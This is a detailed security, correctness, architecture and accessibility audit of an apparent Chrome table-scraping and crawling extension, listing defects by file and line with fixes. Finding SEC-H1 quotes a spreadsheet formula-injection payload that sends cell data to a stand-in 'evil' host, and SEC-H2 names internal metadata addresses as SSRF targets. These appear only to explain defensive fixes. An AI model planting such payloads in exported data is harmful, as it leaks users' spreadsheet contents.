# Review round 2 — full multi-dimension audit (v1.0.0)

A deep, adversarial review across four dimensions run independently: **security & privacy**,
**correctness / concurrency / edge-cases**, **code quality / architecture**, and
**UX / accessibility / MV3 / performance**. Round 1 named the high-level risk themes; this round
enumerates concrete, file-and-line-level defects and gaps. External research was used where it
strengthened a finding (SheetJS CVEs, MV3 service-worker lifecycle, Chrome alarms clamping, WCAG).

Severity: **Critical** (data loss / corruption / silent-wrong in realistic use) ·
**High** (serious defect or exposure, common trigger) · **Medium** (real but bounded / conditional) ·
**Low** (polish, defense-in-depth, edge).

> Nothing here is a happy-path crash; the codebase is disciplined. The dominant themes are
> (a) **crawl concurrency & storage under stress** (four Critical items cluster here), (b) **two
> genuine security sinks** (CSV formula injection, unbounded crawler URLs), and (c) breadth/quality
> debt amplified by the standing "no tests" gap (round-1 C1).

---

## 1. Correctness / concurrency / edge-cases

### Critical

- **CR-1 Tab-close race: one row mutated by two handlers → double-crawl + lost updates** —
  `background/tab-pool.js:113-165, 266-275`. The per-tab timeout callback calls `chrome.tabs.remove`
  while `runOne` is still awaiting; removal fires `onRemoved` → `releaseBackToPending` (attempts+1,
  drain) *and* the awaited call rejects → `handleFailure` mutates the **same** row again. On any page
  slower than `perTabTimeoutMs` (45 s — routine): `attempts` double/triple-counted (retries silently
  halved), and a concurrent drain can open a **second tab for the same URL** before the late
  `handleFailure` runs. **Fix:** make `runOne` the sole row mutator; `inFlight.delete` before
  `tabs.remove` in the timeout path; in `onRemoved` skip records we tore down ourselves.

- **CR-2 Scheduled rescan fires mid-crawl and wipes in-flight progress** —
  `background/scheduler.js:46-58` + `background/source-rescanner.js:125-147`. The alarm handler calls
  `rescanAndQueueNew` then `startJob` with **no check that the job is already running**. The
  non-incremental branch resets every non-skipped row to `pending` (attempts=0, detail=null) and
  writes arrays directly. If a schedule elapses during a live crawl, `in_progress` rows are clobbered;
  completed work is discarded and re-crawled, counters go inconsistent. **Fix:** guard rescan behind
  `job.status !== 'running'`; never reset `in_progress` rows; or quiesce in-flight tabs first.

- **CR-3 Storage-quota exhaustion never checked or handled → silent infinite retry** —
  `background/persistence.js` (all `set` calls). `chrome.storage.local` is capped at 10 MB (no
  `unlimitedStorage`); no write is wrapped, and `quotaNearLimit()`/`evictIfNeeded()` are **defined but
  called from nowhere** (dead code). A large crawl hits the cap; `markDone` throws, `handleFailure`
  also writes and throws, the row stays `in_progress`, logged only to console; on resume it fails
  identically forever with no UI feedback. **Fix:** wrap writes; on quota error pause the job with
  `pausedReason='storage_full'`, surface in badge/UI/Telegram; actually call the eviction helpers.

- **CR-4 Unbounded storage growth: full `sourceRow` stored per row, no crawl eviction** —
  `background/crawl-job.js:32-43`. Each crawl row stores the **entire** source-row snapshot
  (richText + links + images + html) plus the extracted detail; `crawl:*` keys are never evicted. A
  moderately wide/rich source table of a few thousand rows exhausts the 10 MB quota — the direct cause
  of CR-3. **Fix:** strip `sourceRow` to only the cells needed for export merge; cap job size; wire up
  eviction.

### High

- **HI-1 SW death mid-crawl leaks orphaned background tabs** — `background/tab-pool.js:10,121` +
  `resume.js`. `inFlight` (tabId→record) and kill timers are in-memory only; when the MV3 SW is torn
  down mid-crawl the tabs it opened stay **open**, and `resetInFlight` only re-queues rows and opens
  *new* tabs. Repeated SW kills accumulate dozens of hidden tabs. **Fix:** persist tabIds / enumerate
  and close crawl-owned tabs on cold start before re-draining.

- **HI-2 30 s keepalive assumption is wrong below Chrome 120** — `background/scheduler.js:8`
  (`TICK_PERIOD_MIN = 0.5`) vs `manifest.json` `minimum_chrome_version: 114`. Sub-minute alarms only
  exist from Chrome 120+; on 114–119 `periodInMinutes` is clamped to 1 min, but the SW idle-kill is
  30 s, so the SW dies between ticks — the whole crash-resume/keepalive design degrades silently on the
  minimum supported Chrome. **Fix:** raise `minimum_chrome_version` to 120, or keep the SW alive during
  active crawls by another mechanism.

- **HI-3 Field-picker result lost when launched from the popup** — `background/service-worker.js:510-563`
  + `popup/drill-panel.js:439-448`. `DRILL_PICKER_START` opens the picker tab `active:true`, stealing
  focus and closing the popup; delivery of `DRILL_FIELDS_SAVED` relies on a live `onMessage` listener
  that dies with the popup. The documented crash-safe `drill:draft:<id>` + `checkPendingDraft()`
  staging (design/02, and the internal notes) is **not implemented** for this path. Users configuring a crawl
  from the popup silently lose their field selection. **Fix:** implement the documented draft-staging,
  or force the picker to open the side panel.

- **HI-4 Export handlers always report success even on failure** — `background/service-worker.js:388-391`
  (XLSX; same for CSV/JSON/MD/HTML). `sendResponse({success:true})` fires synchronously before the
  async export runs, and `exportXLSX` swallows errors with a bare `console.error`. A corrupt ZIP,
  quota issue, or serialize failure yields a broken/absent download while the UI shows success.
  **Fix:** `await` the export and propagate `{ok:false,error}`; show it.

- **HI-5 `injectExcelTables` re-inflates + re-deflates every ZIP entry → memory blowup** —
  `background/service-worker.js:276-291`. Reassembly decompresses and recompresses every existing
  entry through `Blob`/`DecompressionStream`; a large `sheetN.xml`/`sharedStrings.xml` holds multiple
  full copies and spikes memory. **Fix:** pass untouched entries through as their original compressed
  bytes (store method+raw+crc); only re-deflate the few modified/new XML parts.

- **HI-6 Big jobs load ALL rows into memory and structured-clone them over `sendMessage`** —
  `service-worker.js:476-486` (`DRILL_GET_JOB`), `crawl-job.js:145-171` (`buildMergedTable`). For a
  10k-row job this risks message-size limits and OOM in both SW and popup. **Fix:** paginate row
  fetches for the UI; stream/chunk export.

- **HI-7 Job-wide backoff on *any* transient failure gates all concurrency** —
  `background/tab-pool.js:45-49, 174-178`. `handleFailure` sets `backoffUntil` for every retryable
  failure (one 500, a transient DNS error) and `drainInner` then `continue`s the whole job, blocking
  all N slots up to 30 s — the comment claims "ONLY rate-limit" but the code applies it universally.
  One flaky row throttles the entire crawl. **Fix:** reserve job-wide backoff for `__blocked`/rate-limit;
  use per-row delay for ordinary retries.

### Medium

- **ME-1 Pausing a job can mark in-flight rows `failed` instead of `pending`** — `crawl-job.js:106-115`
  + `tab-pool.js:248-263` (same root cause as CR-1); on resume those rows are skipped.
- **ME-2 All-empty extractions recorded as success** — `content/drill-extractor.js:64-72`,
  `content/extractor.js:438-462`. Soft-404 / different detail layout / missed captcha → job "completes"
  full of blanks with no signal. **Fix:** treat all-empty as soft failure; add a per-job empty-rate warning.
- **ME-3 Standard-table header detection breaks on spanned/gappy header rows** — `content/extractor.js:121`
  (`grid[0].every(c => c && c.isHeader)`); a ragged colspan `undefined` slot makes a real `<th>` row be
  missed → data shifts into headers; colspanned cells also duplicate text across spanned columns.
- **ME-4 `waitForContentChange` observes only direct `<body>` children** — `content/autopager.js:399`
  (`subtree:false`); misses deeper SPA content swaps → premature stop or duplicate extraction.
- **ME-5 Autopager dedup by 32-bit hash + `.children.length` fallback** — `content/autopager.js:17-25,
  283-289, 641-642`. Distinct rows collide (~tens of thousands) and the collider is dropped; virtualized
  lists whose child count doesn't grow misfire the stop logic.
- **ME-6 Detector MutationObserver re-scans whole document on SPA mutations** — `content/detector.js:315-335`;
  full `scanForTables` (broad `querySelectorAll` + `getComputedStyle` per candidate) on every subtree
  change, on every site (`<all_urls>`).
- **ME-7 Incremental `knownUrlSet` grows unbounded in one meta key** — `source-rescanner.js:118-120`;
  a long-lived scheduled job's `crawl:meta:<id>` can hit the per-item quota.
- **ME-8 `coerceCell` corrupts identifiers into numbers** — `service-worker.js:855-877`; ZIP codes,
  phone numbers, order IDs, "00123", "1,234" lose leading zeros / change meaning on XLSX export; no
  per-column opt-out.
- **ME-9 Large XLSX shipped as a base64 `data:` URL** — `service-worker.js:299-306, 984-988`; +33% size,
  large data URLs are unreliable. Prefer a Blob path (needs offscreen doc under MV3).
- **ME-10 `screenshotTable` ignores the crop rect** — `service-worker.js:1198-1213`; downloads the full
  page screenshot instead of the table region (feature silently wrong).

### Low

- Dead locals `anyPending`/`anyDone` (`tab-pool.js:76-77`); weak `generateTableId` hash → id shifts
  across rescans stale `selectedTableId` (`detector.js:20-30`); `normalizeUrl` lowercases the whole
  relative URL on parse failure (`utils/url-normalize.js:19`) can collapse case-sensitive paths;
  `escapeHtml` throws on non-string headers (`service-worker.js:1215`); two `alarms.onAlarm` listeners
  (harmless).

---

## 2. Security & privacy

### High

- **SEC-H1 CSV / Markdown formula injection** — `service-worker.js:994-1019` (CSV), `1056-1087` (MD).
  `exportCSV` quotes only for `,"`/newlines; leading `= + - @ \t \r` is never neutralized. A scraped
  cell like `=HYPERLINK("http://evil/"&A1)` or a DDE payload executes when the CSV is opened in
  Excel/Sheets/LibreOffice → data exfiltration / command prompt. **The XLSX path is safe** (SheetJS
  writes string cells). **Fix:** prefix cells starting with `= + - @ \t \r` with a `'` in `exportCSV`.

- **SEC-H2 Crawler opens arbitrary scraped URLs with no scheme/host allowlist (SSRF-like)** —
  `tab-pool.js:112` (`chrome.tabs.create({url: row.linkUrl})`), `crawl-job.js:23-31`. `extractCell`
  filters only `javascript:`; `file:`, `data:`, `localhost`, RFC1918, and `http://169.254.169.254/…`
  all pass through and are opened **in the user's authenticated session**, scraped, and persisted;
  scheduled rescans recur unattended. **Fix:** enforce an `http(s):` scheme allowlist before
  `tabs.create`; optionally block loopback/link-local/RFC1918 and require opt-in for off-origin hosts.

### Medium

- **SEC-M1 `importAll` writes arbitrary storage keys** — `memory.js:236-244`, `service-worker.js:694-699`.
  Validates only `payload.kind`, then `storage.set(payload.entries)` for **every** key. A malicious
  "memory backup" can overwrite `settings:telegram` (notification hijack) or inject `crawl:job:*`
  (seed a job whose link column points at internal URLs → chains SEC-H2). **Fix:** whitelist keys to
  the `prefs:/fields:/manual:/preset:/history:list/memory:index` namespaces (mirror `exportAll`).
- **SEC-M2 Broad permission surface / always-on `<all_urls>`** — `manifest.json:7-23,35-51`.
  `<all_urls>` + `tabs` + content scripts on every page at `document_end` is the maximum-warning prompt
  and a common store-review rejection. `scripting`+broad host is genuinely needed for the drill
  `executeScript`, but detection could move to `activeTab`; `tabs` is broader than needed. **Fix:**
  `activeTab` + programmatic injection for capture; request host access via `optional_permissions` at
  crawl time; drop `tabs` if `activeTab`/`scripting` suffice.
- **SEC-M3 Telegram bot token plaintext and wholesale-readable** — `persistence.js:21,240-247`,
  `notifier.js:12`, `service-worker.js:792-799` (`DRILL_GET_TELEGRAM` returns the whole config).
  Correctly excluded from memory export and sent only over HTTPS, but any extension context can fetch
  the full token. **Fix (shared build):** scope to session / avoid returning the token wholesale.

### Low / informational

- Prototype-pollution-ish keying from scraped headers `obj[key]` (`service-worker.js:1029`,
  `crawl-job.js:157`, `extractor.js:438-461`) — a header named `__proto__` targets the prototype; no
  live gadget today. Use `Object.create(null)` / guard `__proto__`. · HTML export `img.src` not
  scheme-filtered (`service-worker.js:1089-1164`) — no script exec, but embeds `data:`/tracking pixels.
  · Download filename unsanitized (`service-worker.js:986…`) — Chrome blocks traversal; add a `[^\w.-]`
  guard. · No `sender.id`/`sender.tab` validation in ~50 SW handlers (`386-843`) — **not** reachable
  from web pages (no `externally_connectable`); add `sender.id === chrome.runtime.id` + null-guard
  `sender.tab` at `419`. · `DRILL_PICKER_START` opens a scraped URL in a foreground tab (`510-550`) —
  same scheme-guard concern as SEC-H2. · No robots.txt / rate-limit courtesy beyond after-the-fact
  block detection.
- **Verified safe (do not regress):** all scraped-data DOM rendering is `escapeHtml`-guarded (no
  DOM-XSS found); XLSX export does not formula-inject; every download uses `saveAs:true`; no remote code
  and the MV3 default CSP is intact; **SheetJS 0.20.3 is patched for CVE-2023-30533 and CVE-2024-22363,
  and the vulnerable `read` path is never used** (only `XLSX.write`).

---

## 3. Code quality / architecture

### High

- **CQ-H1 `MSG` single-source is only half-honored — three naming regimes coexist** —
  `utils/messaging.js`, `popup/*.js`, `service-worker.js:386-844`. Content scripts use `MSG.*`; the
  popup loads `messaging.js` but hardcodes literals; the SW can't use `MSG` at all (not in
  `importScripts`) so its 458-line switch is 100% strings. A renamed message silently breaks two of
  three layers, and several `MSG` constants are unused. **Fix:** make the constant table genuinely
  shared (importScripts in SW + reference `MSG.*` in popup) or drop the pretense and document strings.
- **CQ-H2 `messaging.js` has no re-injection guard and bare top-level `const`** — `utils/messaging.js:2`.
  The one content script lacking the house IIFE + `__tcLoaded` guard: reorder it after a consumer →
  `ReferenceError: MSG is not defined` kills the whole content pipeline; a double injection →
  `SyntaxError` on `const` redeclare. **Fix:** wrap in IIFE + `window.__tcMsgLoaded`, hang constants
  off `globalThis`. (Highest-value quick win.)
- **CQ-H3 Pervasive duplication with silent divergence** — five copies of link-from-cell
  (`crawl-job.js:25-30,219-221`, `source-rescanner.js:83-84`, `drill-panel.js:306-309,432-434`); four
  tab-wait loops with different timeouts (`tab-pool.js:233-246`, `source-rescanner.js:8-21`,
  `drill-panel.js:316-323`, `service-worker.js:517-524`); header-signature in **two incompatible
  formats** (JSON-array vs pipe-join) that will never cross-match; three attribute-extraction switches;
  six `escapeHtml` that disagree on `'`. **Fix:** extract a shared `tc-shared.js` (loadable in both
  worlds) — one `extractLink`, `waitTabComplete`, `headerSignature`, `attrValue`, `escapeHtml`.
- **CQ-H4 `service-worker.js` is a 1,222-line god-file with no test seams** — bundles a hand-rolled
  ZIP/CRC codec, six export encoders, badge, wiring, and a 458-line `onMessage` switch. Pure functions
  (`crc32`, `coerceCell`, `cleanText`, `uniqueHeaders`, `buildAOA`) are private with no export → only
  `node --check` is possible. **Fix:** split into `xlsx-zip.js` / `exporters.js` / `router.js`; export
  the pure helpers so a Node smoke test can assert them.

### Medium

- **CQ-M1 `popup.html` is orphaned and docs call it "primary UI"** — `manifest.json:24-31` has no
  `default_popup` and `service-worker.js:368-376` sets `openPanelOnActionClick:true`, so the toolbar
  opens the **side panel**; `popup.html` is unreachable and diverged (no `memory-ui.js`, stale export
  buttons). The README still calls the popup the primary UI. **Fix:** add `default_popup` (and
  bring to parity) or delete it; correct the docs.
- **CQ-M2 Unconditional `console.log` in the crawl hot path** — `tab-pool.js:47,54,61`; floods the SW
  console on every drain/claim/backoff. **Fix:** a `DEBUG` gate.
- **CQ-M3 Vendored SheetJS 0.20.3 unpinned/undocumented** — version only discoverable by grepping the
  minified blob; the 290-line ZIP post-processor is tightly coupled to what this build emits. **Fix:**
  record version + source URL + sha256 in a header comment and in ADR 0003, with a re-verify checklist.
- **CQ-M4 Inconsistent response envelopes** — `{success:true}` vs `{ok:true}`/`{ok:false,error}` vs
  `{data}`/`{tables}` across handlers; callers must remember each shape. **Fix:** one `{ok,data?,error?}`
  envelope via a shared `respond()`.
- **CQ-M5 No input validation at trust boundaries** — `service-worker.js:386` trusts `message.*`;
  `:419` dereferences `sender.tab.id` with no null check (throws for popup sender, never responds);
  memory handlers trust `message.host`/`payload`.
- **CQ-M6 Load-bearing concurrency hacks live only in prose** — the double-drain (`crawl-job.js:283-289`),
  `draining`/`redrainPending` (`tab-pool.js:18-31`), and `appendRows` re-set (`persistence.js:184-186`)
  are explained only in the git-ignored internal notes. **Fix:** short `// WHY:` comments at each site.

### Low + tooling

- Magic numbers/z-indexes scattered & duplicated (8 MB defined twice; timeouts); placeholder/dead code
  (`screenshotTable` no-crop, unused `DRILL_STATUS`/`EXPORT_FORMAT`, dangling `#jobs-list-container`);
  mixed EN/TR UI strings; missing JSDoc on the intricate functions.
- **Recommended minimal tooling (no build step, honors ADR 0001):** (1) `jsconfig.json` + `//@ts-check`
  with a hand-written `types/globals.d.ts` for `chrome`/`XLSX`/`__tc*` — would have caught CQ-H2 and the
  two-format header-signature drift; (2) an ESLint flat config run in CI (`no-undef`, `no-unused-vars`,
  `eqeqeq`, `no-console:warn`); (3) a `node --test` pure-function harness after extracting helpers into a
  `require`-able `shared/` module — **the single highest-leverage item, retiring most of round-1 C1.**

---

## 4. UX / accessibility / MV3 / performance

### High

- **UX-H1 Light-mode "soft" CSS vars are self-referential → render as nothing** — `popup/popup.css:11-20`.
  `--primary-soft: var(--primary-soft)` (and `-softer`/`--success-soft`/`--warning-soft`) resolve only
  in the dark `@media` block; in **light mode** every element using them (icon tiles, active col-toggle,
  badges, status pills) gets a transparent/absent background. **Fix:** give the four vars real
  light-mode values (mirror the correct `--danger-soft`).
- **UX-H2 Dark-mode uses pastel accents as button/badge backgrounds with white text** — `popup.css:551-554`
  (`.btn-primary`), `1067-1076` (`.nav-badge`), `322-331` (`th`), `648-654` (toasts). `#8ab4f8`/`#81c995`/
  `#f28b82` with white text ≈ 1.7–2:1, well below WCAG AA. **Fix:** dark ink on pastel fills, or saturated
  fills for buttons.
- **A11Y-H1 Core controls are non-focusable `div`/`span` with click-only handlers** — table cards
  (`popup.js:198-210`), column toggles (`:342`), field-set chips (`drill-panel.js:237-251`), job cards
  (`jobs-view.js:73-75`), section headers (`popup.js:108`). No `role`/`tabindex`/`aria-pressed`/keydown →
  a keyboard or screen-reader user cannot select a table, toggle a column, expand a section, or open a
  job. **Fix:** real `<button>`s (or role+tabindex+keydown) with ARIA state.
- **PERF-H1 Always-on content scripts run an expensive full-page scan + broad MutationObserver on every
  page** — `manifest.json:35-50`, `content/detector.js:182-338`. Eight scripts inject on `<all_urls>`;
  `scanForTables` queries `[class*="table"|"grid"|"list"|"rows"]` then loops `getComputedStyle` +
  `getBoundingClientRect` per candidate (forced synchronous reflow), re-paid on every SPA mutation — cost
  borne on every site even when the extension is never opened. **Fix:** on-demand injection via
  `activeTab`+`scripting`; narrow the heuristic; scope/disconnect the observer; bail on huge DOMs.

### Medium

- Two contradictory keyboard-shortcut UIs and a **dead `C` binding** (`shortcuts.js:6-14` targets
  `#btn-clipboard`, which no longer exists) — `sidepanel.html:410-429` vs `shortcuts.js:66-88`. ·
  `Ctrl+Shift+T` command collides with Chrome's "reopen closed tab" and likely can't open the side panel
  anyway (`manifest.json:58-65`). · Telegram: you *enable* notify in the drill Advanced `<details>` but
  *configure* it in Jobs→⚙, with no link and no warning if notify is on without a token. · Mixed TR/EN
  UI strings throughout (`jobs-view.js`, `notifier.js`, `selector.js`). · View tabs aren't a real
  `role="tablist"` with `aria-selected`/arrow keys. · Modals lack `role="dialog"`/`aria-modal`/focus
  trap/initial focus, and Esc closes only two of them (`shortcuts.js:44-52`). · Injected overlay row
  checkboxes have no label (`overlay.js:265-268`) and the whole overlay is mouse-only. · Icon-only emoji
  buttons expose no `aria-label`. · Broad up-front permissions (`activeTab`/`optional_permissions`
  candidate; `clipboardWrite` likely unneeded). · Not i18n-ready (no `_locales`/`default_locale`). ·
  **SheetJS ~950 KB `importScripts`ed at the top of the SW** (`service-worker.js:2-14`) is parsed on
  every SW wake (badge ping, alarm tick) though only export needs it — lazy-load on first export. ·
  Overlay scroll/resize + mouseup listeners leak (`overlay.js:128-136` never calls the stashed
  `_cleanup`; `enableRowSelection` re-adds `document` mouseup each toggle) — accumulate on list hover. ·
  Iframe tables never detected (`all_frames:false`).

### Low

- Native `prompt()`/`confirm()` for naming and deletes; leftover `btn-jobs-detach` in the stale
  `popup.html`; focus not managed on view transitions; decorative SVG/emoji not `aria-hidden`; full
  table serialized over `sendMessage` for large auto-paged tables; job auto-refresh rebuilds up to 200
  nodes every 2.5 s while running; RTL overlay checkbox placement (`overlay.js:262`); strict host-page
  CSP may block shadow `<style>` and the body-appended `showPageToast` (`selector.js:847`) — needs a
  live test. · `action` has no `default_title`.

---

## Fix-first (highest effort-to-impact)

1. **CR-1** tab-close race — the single most damaging concurrency defect (routine timeouts corrupt state).
2. **CR-3 + CR-4** storage quota lockup + unbounded `sourceRow` — fix together; large crawls silently die.
3. **CR-2** scheduled rescan clobbering a live crawl.
4. **SEC-H1** CSV formula injection — concrete, high-likelihood, one-line fix.
5. **SEC-H2** crawler URL scheme/host allowlist (blocks SSRF and de-fangs SEC-M1).
6. **HI-4** exports reporting false success; **HI-2** raise `minimum_chrome_version` to 120.
7. **CQ-H2** guard `messaging.js` (top quick win) → then the shared-helpers extraction (CQ-H3) and a
   Node pure-function test harness (retires round-1 C1, which amplifies CR-*/HI-5).
8. **UX-H1/UX-H2** light-mode vars + dark contrast (visibly broken today); **A11Y-H1** make core
   controls focusable.

## Positives worth preserving

Shadow-DOM isolation for overlays; consistently escaped rendering (no DOM-XSS); `saveAs:true` on every
download; no remote code + default CSP; SheetJS patched and read-path unused; per-site memory; first-run
onboarding + empty states; confirm-gated destructive actions; disciplined `globalThis.__tc*` namespacing.
